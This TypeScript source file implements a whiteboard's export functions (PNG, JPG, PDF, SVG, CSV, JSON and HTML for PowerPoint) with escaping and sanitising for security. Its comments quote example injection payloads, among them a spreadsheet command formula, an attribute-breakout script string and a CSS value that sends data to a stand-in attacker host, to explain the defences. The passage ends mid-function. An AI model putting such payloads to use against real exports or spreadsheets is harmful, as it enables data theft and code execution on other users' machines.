/**
 * Canvas export — PNG, JPG, PDF, SVG, JSON.
 *
 * - PNG, JPG and PDF are pictures of the DOM node containing the rendered
 *   canvas (`html-to-image`), or of a part of it: a frame, the selection.
 *   The library loads on the first picture export, so the board's page
 *   doesn't carry it.
 * - SVG export builds a fresh SVG document by walking the object list.
 *   No DOM dependency — runs server-side too. Hand-rolled so we can control
 *   the cyberpunk palette and embed text faithfully.
 * - JSON export is straight serialisation of (board, objects, comments).
 */

import { cropWindow, isImageCrop } from "./image-crop";
import { stampsLine } from "./stamps";
import { THEME_COLORS } from "@/lib/theme/boot-script";
import { guardFormula } from "@/lib/utils/csv";
import { BLANK_IMAGE } from "@/lib/utils/export-skip";
import { objectText } from "./search";
import type {
  Whiteboard,
  WhiteboardObject,
  WhiteboardText,
  WhiteboardCommentThread,
} from "@/lib/stores/workspace-types";
import { boundingBoxOfFlatPoints, boundingBoxOfPoints, type Rect } from "@/lib/geometry/bbox";
import { pdfOfImages, type PdfPage } from "@/lib/whiteboard/pdf-file";
import { routeConnector, arrowheadPoints } from "@/lib/geometry/path-routing";
import { flatPointsToPath } from "@/lib/whiteboard/freehand";
import { plainLines } from "@/lib/whiteboard/plain-lines";
import { textSide } from "@/lib/whiteboard/text-side";
import { cardStatusLabel } from "@/app/(tools)/canvas/lib/kanban-columns";
import { LIGHT_PAPER, onPaper, type BoardPaper } from "@/lib/whiteboard/paper-ink";
import { isShapeObject, isShapeVariant, opacityOf, shapePath } from "@/lib/whiteboard/shape-kinds";

/**
 * Starts fetching the image library as an Export menu opens, so a picture
 * format's click (PNG, JPG, PDF, frames as PDF pages) doesn't wait for the
 * download. A library that can't load fails the export itself, not this.
 */
export function preloadImageExport(): void {
  void import("html-to-image").catch(() => undefined);
}

/**
 * Escape a user-controlled string for safe interpolation into HTML markup
 * (NOT XML/SVG — see `escapeXml` for that). Maps the five HTML-significant
 * characters to entity references. Used by `exportPptx`
 * where the board's name flows into `<title>`, `<h1>`, and `alt`
 * attributes; without escaping, a board named `<img onerror=...>` would
 * inject runnable HTML when the exported document is opened in a browser.
 */
function escapeHtml(s: string): string {
  return s.replace(/[<>&"']/g, (c) => {
    switch (c) {
      case "<":
        return "&lt;";
      case ">":
        return "&gt;";
      case "&":
        return "&amp;";
      case '"':
        return "&quot;";
      case "'":
        return "&#39;";
      default:
        return c;
    }
  });
}

/**
 * Choose the canvas background colour for raster exports so the PNG/JPG
 * matches the board on screen: pure black in high contrast, otherwise the dark
 * ground a board keeps in both comic themes (`.board-stage` in globals.css), so
 * the near-white text boards default to stays readable. Safe without `document`.
 */
function bgColor(): string {
  if (typeof document === "undefined") return THEME_COLORS.dark;
  if (paperNow() === "light") return LIGHT_PAPER;
  return document.documentElement.classList.contains("hc") ? THEME_COLORS.hc : THEME_COLORS.dark;
}

/** The paper the board shows on now (canvas/hooks/use-board-paper): an export has the same. */
function paperNow(): BoardPaper {
  if (typeof document === "undefined") return "dark";
  return document.documentElement.getAttribute("data-board-paper") === "light" ? "light" : "dark";
}

/** The drawn SVG's own colours on each paper, as globals.css has them for the board. */
const SVG_COLORS = {
  dark: {
    page: "#0b0f17",
    ground: "#0b0f17",
    card: "#1e293b",
    line: "#475569",
    ink: "#e5e7eb",
    soft: "#94a3b8",
    blue: "#60a5fa",
  },
  light: {
    page: LIGHT_PAPER,
    ground: "#ffffff",
    card: "#ffffff",
    line: "#7b8a90",
    ink: "#17242a",
    soft: "#52626a",
    blue: "#1d4ed8",
  },
} as const;

/** Each line of a drawing's text reads in its own language's direction, as on the board (globals.css). */
const TEXT_DIRECTION_SVG = "<style>text, tspan, div { unicode-bidi: plaintext }</style>";

/** Which part of the board a picture takes, and how. */
export interface CaptureOptions {
  /** Only this part of `node`, px from its top left; all of it without. */
  crop?: Rect;
  /** Only these objects (by id), and the board under them; all without. */
  only?: ReadonlySet<string>;
  /** Pixels to a px on screen: 2 by default, for a crisp picture on any screen. */
  pixelRatio?: number;
}

/**
 * `node` (the canvas viewport) as a picture.
 *
 * NOTE: this captures whatever's CURRENTLY rendered: the viewport's
 * camera (pan/zoom) is as it is on screen. Callers that want the whole
 * board, a frame or the selection fit the camera to it first
 * (hooks/use-board-export) and say where it then is (`crop`).
 *
 * `cacheBust` defeats cross-origin image caching that can leave stale
 * frames in screenshots after a hot reload. Anything flagged with the
 * `data-canvas-export-ignore` attribute (toolbars, zoom controls, the
 * minimap, comment pins, etc.) stays out, so the picture is the board and
 * not the whole UI shell.
 */
async function capture(node: HTMLElement, opts: CaptureOptions = {}): Promise<HTMLCanvasElement> {
  const { crop, only, pixelRatio = 2 } = opts;
  // Loaded on the first picture export; one that can't load fails the export.
  const { toCanvas } = await import("html-to-image");
  const whole = await toCanvas(node, {
    cacheBust: true,
    pixelRatio,
    backgroundColor: bgColor(),
    // A picture that can't be fetched is left blank, and the rest is exported.
    imagePlaceholder: BLANK_IMAGE,
    filter: (n) => {
      if (!(n instanceof Element)) return true;
      if (n.hasAttribute("data-canvas-export-ignore")) return false;
      const id = only && n.getAttribute("data-canvas-object-id");
      return !id || only.has(id);
    },
  });
  if (!crop) return whole;
  // As drawn: a very large picture is drawn smaller than asked.
  const k = whole.width / Math.max(1, node.clientWidth);
  const part = document.createElement("canvas");
  part.width = Math.max(1, Math.round(crop.w * k));
  part.height = Math.max(1, Math.round(crop.h * k));
  const ctx = part.getContext("2d");
  if (!ctx) return whole;
  ctx.fillStyle = bgColor();
  ctx.fillRect(0, 0, part.width, part.height);
  ctx.drawImage(whole, -Math.round(crop.x * k), -Math.round(crop.y * k));
  return part;
}

export async function exportPng(
  node: HTMLElement,
  filename = "canvas.png",
  opts?: CaptureOptions
): Promise<void> {
  downloadBlob(await blobOf(await capture(node, opts), "image/png"), filename);
}

/**
 * JPG export: the same picture as the PNG but with lossy compression.
 * Smaller file, slightly less crisp text. Good for sharing snapshots over
 * Slack / email.
 */
export async function exportJpg(
  node: HTMLElement,
  filename = "canvas.jpg",
  opts?: CaptureOptions
): Promise<void> {
  downloadBlob(await blobOf(await capture(node, opts), "image/jpeg"), filename);
}

/** One page of a PDF: the picture `opts` takes of `node` (pdf-file). */
export async function capturePdfPage(node: HTMLElement, opts?: CaptureOptions): Promise<PdfPage> {
  const canvas = await capture(node, opts);
  const jpeg = new Uint8Array(await (await blobOf(canvas, "image/jpeg")).arrayBuffer());
  return { jpeg, width: canvas.width, height: canvas.height };
}

/** Saves `pages` as one PDF file. */
export function exportPdf(pages: readonly PdfPage[], filename = "canvas.pdf"): void {
  const file = pdfOfImages(pages, filename.replace(/\.pdf$/, ""));
  downloadBlob(new Blob([file as BlobPart], { type: "application/pdf" }), filename);
}

/** The canvas as a file; it fails, rather than saving nothing, on a picture too large to draw. */
function blobOf(canvas: HTMLCanvasElement, type: "image/png" | "image/jpeg"): Promise<Blob> {
  return new Promise((resolve, reject) =>
    canvas.toBlob(
      (blob) => (blob ? resolve(blob) : reject(new Error("The picture is too large"))),
      type,
      0.92
    )
  );
}

function downloadBlob(blob: Blob, filename: string): void {
  const url = URL.createObjectURL(blob);
  triggerDownload(url, filename);
  // Once the browser has taken it.
  window.setTimeout(() => URL.revokeObjectURL(url), 60_000);
}

/**
 * Exports an .html file that PowerPoint can import — NOT a real .pptx.
 *
 * PowerPoint reads SVG natively (since 2016) and we already produce
 * clean SVG via `exportSvg`. The exported HTML embeds the SVG and uses
 * Office's `mso-` prefixed XML mime so opening with `Open With →
 * PowerPoint` is recognised as a single-slide presentation. The user
 * then saves back as .pptx. Not perfect, but avoids shipping
 * `pptxgenjs` (~80 KB) for a feature most users will rarely touch.
 */
export function exportPptx(
  board: import("@/lib/stores/workspace-types").Whiteboard,
  objects: readonly import("@/lib/stores/workspace-types").WhiteboardObject[],
  filename = "canvas.html"
): void {
  // Reuse the SVG export to get the same XSS-safe attribute escaping
  // and full type coverage. The browser saves SVG as base64 inside the
  // anchor, but that breaks Office's HTML reader; we inline the SVG.
  const allPoints: { x: number; y: number }[] = [];
  for (const o of objects) {
    allPoints.push({ x: o.x, y: o.y });
    allPoints.push({ x: o.x + o.w, y: o.y + o.h });
  }
  if (allPoints.length === 0) return;
  // Re-derive a fresh SVG string using the same walker as exportSvg.
  // We could refactor exportSvg to return the string instead of
  // download, but inline here for brevity.
  // SECURITY: board.name is user-controlled (and interpolated into
  // <title>, <h1>, and the <img alt=…> attribute below). Use the
  // shared `escapeHtml` helper.
  const escName = escapeHtml(board.name || "Canvas");
  // Use the SVG export internals — we duplicate the bbox/walker logic
  // rather than refactor because the export.ts SVG path writes directly
  // to a data URL. For PowerPoint we need the inline string.
  // Simpler: rely on the actual SVG download as a sibling step, and
  // produce an HTML wrapper that references it would be cross-origin.
  // Inline it here directly:
  const dataUrl = svgDataUrlOf(board, objects);
  const colors = SVG_COLORS[paperNow()];
  const html = `<!doctype html>
<html xmlns:o="urn:schemas-microsoft-com:office:office"
      xmlns:w="urn:schemas-microsoft-com:office:word"
      xmlns:m="http://schemas.microsoft.com/office/2004/12/omml"
      xmlns="http://www.w3.org/1999/xhtml">
<head>
  <meta charset="utf-8" />
  <meta name="ProgId" content="PowerPoint.Slide" />
  <meta name="Generator" content="agile-toolkit canvas" />
  <title>${escName}</title>
  <style>
    body { margin: 0; background: ${colors.page}; }
    img { max-width: 100%; display: block; margin: 0 auto; }
  </style>
</head>
<body>
  <h1 style="font-family: ui-sans-serif, system-ui, sans-serif; color: ${colors.ink}; padding: 20px;">${escName}</h1>
  <img src="${dataUrl}" alt="${escName}" />
  <p style="font-family: ui-sans-serif, system-ui, sans-serif; color: ${colors.soft}; padding: 20px; font-size: 12px;">
    Open this file with PowerPoint or import via "Insert → Picture" to embed the canvas as a slide.
  </p>
</body>
</html>`;
  const blob = new Blob([html], { type: "text/html;charset=utf-8" });
  const url = URL.createObjectURL(blob);
  triggerDownload(url, filename);
  // 60s revoke window — slow browsers (Safari iOS) and "Save As…" dialogs
  // can hold the blob URL for tens of seconds before the download
  // actually starts. The earlier 1s timeout occasionally raced the
  // download on slow networks and produced an empty file.
  setTimeout(() => URL.revokeObjectURL(url), 60_000);
}

/** Internal helper: reuse the same SVG generator as exportSvg but
 * return a data URL instead of triggering a download. */
function svgDataUrlOf(
  board: import("@/lib/stores/workspace-types").Whiteboard,
  objects: readonly import("@/lib/stores/workspace-types").WhiteboardObject[]
): string {
  const allPoints: { x: number; y: number }[] = [];
  for (const o of objects) {
    allPoints.push({ x: o.x, y: o.y });
    allPoints.push({ x: o.x + o.w, y: o.y + o.h });
  }
  const bbox = boundingBoxOfPoints(allPoints);
  const pad = 40;
  const W = Math.max(800, bbox.w + pad * 2);
  const H = Math.max(600, bbox.h + pad * 2);
  const offX = -bbox.x + pad;
  const offY = -bbox.y + pad;
  const elems: string[] = [];
  const objectById = new Map(objects.map((o) => [o.id, o]));
  const paper = paperNow();
  const ordered = [...onPaper(objects, paper)].sort((a, b) => a.z - b.z);
  for (const o of ordered) elems.push(svgForObject(o, offX, offY, objectById, paper));
  const svg = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="${W}" height="${H}" viewBox="0 0 ${W} ${H}">
<rect x="0" y="0" width="${W}" height="${H}" fill="${SVG_COLORS[paper].page}"/>
${TEXT_DIRECTION_SVG}
<title>${escapeXml(board.name)}</title>
${elems.join("\n")}
</svg>`;
  return `data:image/svg+xml;charset=utf-8,${encodeURIComponent(svg)}`;
}

/**
 * CSV export — one row per text-bearing object. Columns: id, type,
 * frame (label of containing frame, if any), content, tags, x, y.
 * Useful for analysing brainstorm output offline.
 *
 * The output is prefixed with a UTF-8 BOM (`﻿`) so Excel/LibreOffice
 * detect the encoding instead of defaulting to the OS locale codepage —
 * without the BOM, accented characters (José, Müller, naïve) render as
 * mojibake when the file is double-clicked open in Excel on Windows.
 */
export function exportCsv(
  objects: readonly {
    type: string;
    id: string;
    x: number;
    y: number;
    tags?: string[];
    frameId?: string;
  }[] &
    readonly import("@/lib/stores/workspace-types").WhiteboardObject[],
  filename = "canvas.csv"
): void {
  const frameLabels = new Map<string, string>();
  for (const o of objects) {
    if (o.type === "frame" && "label" in o)
      frameLabels.set(o.id, (o as { label: string }).label || "");
  }
  // Excel / LibreOffice / Sheets interpret a cell as a formula when its
  // first character is `=`, `+`, `-`, `@`, TAB, or CR. A board exported by
  // one user and opened by another could otherwise be a vector for
  // arbitrary spreadsheet formulae (`=cmd|'/c calc'!A0`, `=HYPERLINK(...)`,
  // exfiltration via `=WEBSERVICE(...)`). Prefixing with a single quote
  // forces literal interpretation — the leading quote is hidden in the
  // cell but the rest of the value displays unchanged.
  // R5: previously checked only the FIRST char. A multi-line cell whose
  // SECOND line starts with `=` is preserved inside `"..."` quoting and
  // Excel reads each line of a quoted cell as a continuation — so the
  // formula on line 2 still executes. Quote-prefix every line that
  // begins with a dangerous char. The whole cell is judged again at the
  // end: "-5" is a number only when nothing follows it ("-5" over
  // "*cmd|…" is one formula).
  const escapeCsv = (s: string) => {
    const lines = s
      .split(/(\r\n|\r|\n)/)
      .map((part) => {
        // The capturing split keeps the line separators as their own
        // elements. They must pass through untouched — the dangerous-char
        // class includes `\r`, so prefixing here would insert a stray `'`
        // before every CR (e.g. a Windows-pasted "\r\n" cell). Only guard
        // actual content lines.
        if (part === "\r\n" || part === "\r" || part === "\n") return part;
        return guardFormula(part);
      })
      .join("");
    return `"${guardFormula(lines).replace(/"/g, '""')}"`;
  };
  const rows: string[] = ["id,type,frame,content,tags,x,y"];
  for (const o of objects) {
    const text = objectText(o) ?? "";
    if (text.length === 0 && o.type !== "card") continue;
    const frame = o.frameId ? (frameLabels.get(o.frameId) ?? "") : "";
    rows.push(
      [
        escapeCsv(o.id),
        o.type,
        escapeCsv(frame),
        escapeCsv(text.replace(/\n/g, " ").trim()),
        escapeCsv((o.tags ?? []).join(",")),
        Math.round(o.x),
        Math.round(o.y),
      ].join(",")
    );
  }
  // U+FEFF BOM — Excel's CSV importer reads this as the UTF-8 sniff
  // marker and treats the rest of the file as UTF-8 instead of cp1252.
  // R5: rows joined with `\r\n` (Windows-style) — Excel-on-Windows
  // expects CRLF between rows; bare `\n` produces a single-line cell
  // in Excel 2007 and some legacy CSV consumers.
  const csvText = "﻿" + rows.join("\r\n");
  const dataUrl = `data:text/csv;charset=utf-8,${encodeURIComponent(csvText)}`;
  triggerDownload(dataUrl, filename);
}

export function exportJson(
  board: Whiteboard,
  objects: readonly WhiteboardObject[],
  comments: readonly WhiteboardCommentThread[],
  filename = "canvas.json"
): void {
  const payload = {
    schema: "agile-toolkit/canvas/v1",
    board,
    objects,
    comments,
  };
  const dataUrl = `data:application/json;charset=utf-8,${encodeURIComponent(JSON.stringify(payload, null, 2))}`;
  triggerDownload(dataUrl, filename);
}

export function exportSvg(
  board: Whiteboard,
  objects: readonly WhiteboardObject[],
  filename = "canvas.svg"
): void {
  // Compute bbox of everything so we can size the SVG to fit.
  const allPoints: { x: number; y: number }[] = [];
  for (const o of objects) {
    allPoints.push({ x: o.x, y: o.y });
    allPoints.push({ x: o.x + o.w, y: o.y + o.h });
  }
  const bbox = boundingBoxOfPoints(allPoints);
  const pad = 40;
  const W = Math.max(800, bbox.w + pad * 2);
  const H = Math.max(600, bbox.h + pad * 2);
  const offX = -bbox.x + pad;
  const offY = -bbox.y + pad;

  const elems: string[] = [];
  const objectById = new Map(objects.map((o) => [o.id, o]));

  // Render in z-order — back to front.
  const paper = paperNow();
  const ordered = [...onPaper(objects, paper)].sort((a, b) => a.z - b.z);
  for (const o of ordered) {
    elems.push(svgForObject(o, offX, offY, objectById, paper));
  }

  const svg = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="${W}" height="${H}" viewBox="0 0 ${W} ${H}">
<rect x="0" y="0" width="${W}" height="${H}" fill="${SVG_COLORS[paper].page}"/>
${TEXT_DIRECTION_SVG}
<title>${escapeXml(board.name)}</title>
${elems.join("\n")}
</svg>`;
  const dataUrl = `data:image/svg+xml;charset=utf-8,${encodeURIComponent(svg)}`;
  triggerDownload(dataUrl, filename);
}

function svgForObject(
  o: WhiteboardObject,
  offX: number,
  offY: number,
  byId: Map<string, WhiteboardObject>,
  paper: BoardPaper
): string {
  const svg = opaqueSvgForObject(o, offX, offY, byId, SVG_COLORS[paper]);
  const opacity = isShapeObject(o) || o.type === "image" ? opacityOf(o) : 1;
  const drawn = svg && opacity < 1 ? `<g opacity="${opacity}">${svg}</g>` : svg;
  return drawn + stampsSvg(o, offX, offY);
}

/** The stamps people left on `o`, along its foot (the board's stamp-badges). */
function stampsSvg(o: WhiteboardObject, offX: number, offY: number): string {
  const line = stampsLine(o);
  if (!line) return "";
  return `<text x="${o.x + offX + 6}" y="${o.y + offY + o.h + 14}" fill="#64748b" font-family="sans-serif" font-size="13" xml:space="preserve">${escapeXml(line)}</text>`;
}

/** An object's SVG before its opacity (a shape's or an image's) goes round it. */
function opaqueSvgForObject(
  o: WhiteboardObject,
  offX: number,
  offY: number,
  byId: Map<string, WhiteboardObject>,
  c: (typeof SVG_COLORS)[BoardPaper]
): string {
  const x = o.x + offX;
  const y = o.y + offY;
  // SECURITY: every value that lands in an SVG attribute below could be
  // user-controlled (color picker, clipboard paste, cross-tool import,
  // realtime patch from peer). Without escaping, an attacker could break
  // out of an attribute and inject `onload=` / `onmouseover=` event
  // handlers that execute when the SVG is opened in a browser. We pipe
  // EVERY string-typed user input through escapeAttr; numeric inputs
  // (sizes, positions, font weights) are stringified by the template and
  // are safe.
  switch (o.type) {
    case "sticky":
      // SECURITY: `o.textColor` lands INSIDE a `style="..."` declaration
      // — escapeAttr only HTML-encodes the value, but the browser then
      // CSS-parses the result, where a value like
      //   red;background-image:url(http://attacker.example/?steal=…)
      // would inject an extra `background-image` rule (data exfiltration
      // when the exported SVG is opened in a browser). object-validator
      // already restricts colors at ingest, but apply the strict CSS
      // color whitelist here too — defense-in-depth and protection for
      // legacy data that pre-dates the validator.
      return `<g><rect x="${x}" y="${y}" width="${o.w}" height="${o.h}" fill="${escapeAttr(o.color)}" rx="6" />
<foreignObject x="${x}" y="${y}" width="${o.w}" height="${o.h}">
  <div xmlns="http://www.w3.org/1999/xhtml" style="font:14px sans-serif;color:${safeStyleColor(o.textColor, "#0b0f17")};padding:10px;box-sizing:border-box;white-space:pre-wrap;word-wrap:break-word;">${escapeXml(plainLines(o.content).join("\n"))}</div>
</foreignObject></g>`;
    case "rect":
      if (isShapeVariant(o.variant)) {
        return `<path d="${shapePath(o.variant, x, y, o.w, o.h)}" fill="${escapeAttr(o.fill ?? "none")}" stroke="${escapeAttr(o.stroke ?? c.line)}" stroke-width="${o.strokeWidth ?? 1}" />`;
      }
      return `<rect x="${x}" y="${y}" width="${o.w}" height="${o.h}" fill="${escapeAttr(o.fill ?? "none")}" stroke="${escapeAttr(o.stroke ?? c.line)}" stroke-width="${o.strokeWidth ?? 1}" />`;
    case "ellipse":
      return `<ellipse cx="${x + o.w / 2}" cy="${y + o.h / 2}" rx="${o.w / 2}" ry="${o.h / 2}" fill="${escapeAttr(o.fill ?? "none")}" stroke="${escapeAttr(o.stroke ?? c.line)}" stroke-width="${o.strokeWidth ?? 1}" />`;
    case "diamond":
      return `<polygon points="${x + o.w / 2},${y} ${x + o.w},${y + o.h / 2} ${x + o.w / 2},${y + o.h} ${x},${y + o.h / 2}" fill="${escapeAttr(o.fill ?? "none")}" stroke="${escapeAttr(o.stroke ?? c.line)}" stroke-width="${o.strokeWidth ?? 1}" />`;
    case "triangle":
      return `<polygon points="${x + o.w / 2},${y} ${x + o.w},${y + o.h} ${x},${y + o.h}" fill="${escapeAttr(o.fill ?? "none")}" stroke="${escapeAttr(o.stroke ?? c.line)}" stroke-width="${o.strokeWidth ?? 1}" />`;
    case "line":
    case "arrow": {
      const x2 = x + o.w;
      const y2 = y + o.h;
      const dash = o.dashed ? `stroke-dasharray="6 4"` : "";
      const stroke = escapeAttr(o.stroke);
      let s = `<line x1="${x}" y1="${y}" x2="${x2}" y2="${y2}" stroke="${stroke}" stroke-width="${o.strokeWidth}" ${dash} />`;
      const way = unitVec(x2 - x, y2 - y);
      const size = Math.max(8, o.strokeWidth * 3);
      if (o.type === "arrow") {
        s += `<polygon points="${arrowheadPoints({ x: x2, y: y2 }, way, size)}" fill="${stroke}" />`;
      }
      if (o.arrowStart) {
        const back = { x: -way.x, y: -way.y };
        s += `<polygon points="${arrowheadPoints({ x, y }, back, size)}" fill="${stroke}" />`;
      }
      return s + lineLabelSvg(o.label, { x: (x + x2) / 2, y: (y + y2) / 2 }, stroke, c.ground);
    }
    case "connector": {
      const from = byId.get(o.fromId);
      const to = byId.get(o.toId);
      if (!from || !to) return "";
      const path = routeConnector(
        { x: from.x + offX, y: from.y + offY, w: from.w, h: from.h },
        { x: to.x + offX, y: to.y + offY, w: to.w, h: to.h },
        o.routing,
        o.fromAnchor,
        o.toAnchor,
        o.bend
      );
      const dash = o.dashed ? `stroke-dasharray="6 4"` : "";
      const stroke = escapeAttr(o.stroke);
      let s = `<path d="${path.d}" fill="none" stroke="${stroke}" stroke-width="${o.strokeWidth}" ${dash} />`;
      if (o.arrowEnd) {
        const pts = arrowheadPoints(path.end, path.endTangent, Math.max(8, o.strokeWidth * 3));
        s += `<polygon points="${pts}" fill="${stroke}" />`;
      }
      if (o.arrowStart) {
        const pts = arrowheadPoints(path.start, path.startTangent, Math.max(8, o.strokeWidth * 3));
        s += `<polygon points="${pts}" fill="${stroke}" />`;
      }
      return s + lineLabelSvg(o.label, path.middle, stroke, c.ground);
    }
    case "text":
      return textSvg(o, x, y);
    case "freehand": {
      // Translate the freehand points by the offset. `points` is always
      // stride-2; the optional parallel `pressures` array, when present
      // and length-matched, drives a perfect-freehand fill export. Old
      // boards without `pressures` keep the simple polyline export.
      const flat: number[] = [];
      for (let i = 0; i + 1 < o.points.length; i += 2) {
        flat.push(o.points[i] + offX, o.points[i + 1] + offY);
      }
      const hasPressures = Array.isArray(o.pressures) && o.pressures.length === o.points.length / 2;
      // A highlighter's see-through ink, as the board draws it.
      const ink =
        typeof o.opacity === "number" && o.opacity >= 0.1 && o.opacity < 1
          ? ` opacity="${o.opacity}"`
          : "";
      if (hasPressures) {
        // Interleave pressures into stride-3 for perfect-freehand. Same
        // `size = strokeWidth` mapping as the live renderer so exports
        // look identical to what the user saw.
        const tri: number[] = [];
        for (let i = 0, p = 0; i + 1 < flat.length; i += 2, p += 1) {
          tri.push(flat[i], flat[i + 1], o.pressures![p]);
        }
        const d = flatPointsToPath(tri, { size: o.strokeWidth }, true);
        const bb = boundingBoxOfFlatPoints(flat);
        void bb;
        return `<path d="${d}" fill="${escapeAttr(o.stroke)}"${ink} />`;
      }
      const pts = [];
      for (let i = 0; i < flat.length; i += 2) pts.push(`${flat[i]},${flat[i + 1]}`);
      const bb = boundingBoxOfFlatPoints(flat); // ensure import is used
      void bb;
      return `<polyline points="${pts.join(" ")}" fill="none" stroke="${escapeAttr(o.stroke)}" stroke-width="${o.strokeWidth}" stroke-linecap="round" stroke-linejoin="round"${ink} />`;
    }
    case "image":
      // SECURITY: o.src is user-controlled (data URL or paste-from-other-canvas)
      // and lands inside an attribute; without escaping, an attacker who can
      // set the src to e.g. `"/><script>...</script><img src="` would break
      // out of the attribute and execute arbitrary SVG/HTML when the exported
      // file is opened in a browser. We also reject javascript:/vbscript: URIs
      // outright — they have no legitimate use in our image src.
      if (o.crop && isImageCrop(o.crop)) {
        // The part shown, as a window on the whole picture: the inner svg
        // is as wide as the picture's own shape, and clips to the part.
        const { crop } = o;
        const win = cropWindow(crop, o.w, o.h);
        return `<svg x="${x + win.x}" y="${y + win.y}" width="${win.w}" height="${win.h}" viewBox="${crop.x * crop.r} ${crop.y} ${crop.w * crop.r} ${crop.h}" preserveAspectRatio="none" overflow="hidden"><image x="0" y="0" width="${crop.r}" height="1" href="${escapeAttr(sanitizeUrl(o.src))}" preserveAspectRatio="none" /></svg>`;
      }
      return `<image x="${x}" y="${y}" width="${o.w}" height="${o.h}" href="${escapeAttr(sanitizeUrl(o.src))}" preserveAspectRatio="${o.fit === "cover" ? "xMidYMid slice" : "xMidYMid meet"}" />`;
    case "frame":
      return `<g><rect x="${x}" y="${y}" width="${o.w}" height="${o.h}" fill="${escapeAttr(o.fill ?? "none")}" stroke="${c.line}" stroke-dasharray="4 4" rx="8" />
<text x="${x + 12}" y="${y + 20}" font-size="14" fill="${c.soft}">${escapeXml(o.label)}</text></g>`;
    case "embed":
      return `<rect x="${x}" y="${y}" width="${o.w}" height="${o.h}" fill="${c.card}" stroke="${c.line}" />
<text x="${x + o.w / 2}" y="${y + o.h / 2}" font-size="12" fill="${c.soft}" text-anchor="middle">${escapeXml(o.kind)}: ${escapeXml((o.src ?? "").slice(0, 40))}</text>`;
    case "timer": {
      // Static snapshot of the timer's current remaining seconds. The
      // exported SVG won't tick — exports are point-in-time.
      const remaining =
        o.running && o.startedAt
          ? Math.max(0, o.durationSec - (Date.now() - o.startedAt) / 1000)
          : (o.remainingSec ?? o.durationSec);
      const m = Math.floor(remaining / 60);
      const s = Math.floor(remaining % 60);
      const label = `${m}:${s.toString().padStart(2, "0")}`;
      return `<g><rect x="${x}" y="${y}" width="${o.w}" height="${o.h}" fill="${c.ground}" stroke="${c.line}" stroke-width="2" rx="10" />
<text x="${x + o.w / 2}" y="${y + o.h / 2 + 6}" font-size="${Math.min(36, o.h * 0.45)}" fill="${c.ink}" text-anchor="middle" font-family="ui-monospace, monospace" font-weight="700">${label}</text>
${o.label ? `<text x="${x + o.w / 2}" y="${y + 14}" font-size="11" fill="${c.soft}" text-anchor="middle">${escapeXml(o.label)}</text>` : ""}</g>`;
    }
    case "voting": {
      // Render the question + option list. Tallies only shown if revealed.
      const total = Object.keys(o.votes).length;
      const optsText = o.options.slice(0, 8).join(" · ");
      return `<g><rect x="${x}" y="${y}" width="${o.w}" height="${o.h}" fill="${c.ground}" stroke="${c.line}" stroke-width="2" rx="10" />
<text x="${x + 10}" y="${y + 20}" font-size="13" fill="${c.ink}" font-weight="600">${escapeXml((o.question || "Untitled vote").slice(0, 40))}</text>
<text x="${x + 10}" y="${y + 40}" font-size="11" fill="${c.soft}">${escapeXml(optsText)}</text>
<text x="${x + 10}" y="${y + o.h - 10}" font-size="10" fill="${c.soft}">${total} vote${total === 1 ? "" : "s"}${o.revealed ? "" : " (hidden)"}</text></g>`;
    }
    case "card": {
      // Static card snapshot: title + chips for assignee/due/points.
      const cardColor = escapeAttr(o.color ?? "#00f0ff");
      const chips: string[] = [];
      if (o.assignee) chips.push(`@${o.assignee}`);
      if (typeof o.points === "number") chips.push(`${o.points}pt`);
      const column = cardStatusLabel(o, Array.from(byId.values()));
      if (column) chips.push(column);
      const chipText = chips.join(" · ");
      return `<g><rect x="${x}" y="${y}" width="${o.w}" height="${o.h}" fill="${c.card}" stroke="${c.line}" stroke-width="1" rx="6" />
<rect x="${x}" y="${y}" width="4" height="${o.h}" fill="${cardColor}" />
<text x="${x + 10}" y="${y + 18}" font-size="13" fill="${c.ink}" font-weight="600">${escapeXml((o.title || "Card").slice(0, 50))}</text>
${o.description ? `<text x="${x + 10}" y="${y + 36}" font-size="11" fill="${c.soft}">${escapeXml(o.description.slice(0, 60))}</text>` : ""}
${chipText ? `<text x="${x + 10}" y="${y + o.h - 10}" font-size="10" fill="${c.soft}">${escapeXml(chipText)}</text>` : ""}</g>`;
    }
    case "kanban": {
      // Render the frame outline + column dividers + headers.
      const cols = o.columns;
      const colWidth = o.w / cols.length;
      let segments = `<g><rect x="${x}" y="${y}" width="${o.w}" height="${o.h}" fill="rgba(96, 165, 250, 0.05)" stroke="#60a5fa" stroke-width="1.5" stroke-dasharray="6 4" rx="8" />
<text x="${x + 12}" y="${y - 6}" font-size="14" fill="${c.blue}">▣ ${escapeXml(o.label)}</text>`;
      for (let i = 0; i < cols.length; i++) {
        if (i > 0) {
          segments += `<line x1="${x + i * colWidth}" y1="${y}" x2="${x + i * colWidth}" y2="${y + o.h}" stroke="rgba(96, 165, 250, 0.3)" />`;
        }
        const label = (o.columnLabels?.[i] ?? cols[i]).replace(/_/g, " ").toUpperCase();
        segments += `<text x="${x + i * colWidth + 8}" y="${y + 18}" font-size="10" fill="${c.blue}" letter-spacing="0.5">${escapeXml(label)}</text>`;
      }
      return segments + "</g>";
    }
    default:
      return "";
  }
}

/** A letter's usual width, in ems: enough to say where a line would wrap. */
const LETTER_EM = 0.52;

/**
 * A text box as SVG text, a line each: SVG wraps nothing itself. A line too
 * long for the box is broken at a space, about where the board breaks it,
 * unless the box is no taller than its lines (then none of them wrapped).
 */
function textSvg(o: WhiteboardText, x: number, y: number): string {
  const lineHeight = o.fontSize * 1.5;
  const lines = plainLines(o.content);
  const wraps = Math.round(o.h / lineHeight) > lines.length;
  const most = Math.max(1, Math.floor(o.w / (o.fontSize * LETTER_EM)));
  const drawn = wraps ? lines.flatMap((line) => wrapLine(line, most)) : lines;
  const align = o.align ?? textSide(o.content);
  const [at, anchor] =
    align === "center"
      ? [x + o.w / 2, "middle"]
      : align === "right"
        ? [x + o.w, "end"]
        : [x, "start"];
  const spans = drawn
    .map(
      (line, i) =>
        `<tspan x="${at}" y="${y + o.fontSize + i * lineHeight}">${escapeXml(line)}</tspan>`
    )
    .join("");
  return `<text font-size="${o.fontSize}" fill="${escapeAttr(o.color)}" font-weight="${o.fontWeight ?? 400}" text-anchor="${anchor}" xml:space="preserve">${spans}</text>`;
}

/** `line` in pieces of at most `most` letters, broken at spaces (a longer word stays whole). */
function wrapLine(line: string, most: number): string[] {
  const out = [""];
  for (const word of line.split(" ")) {
    const last = out[out.length - 1];
    if (last && last.length + 1 + word.length > most) out.push(word);
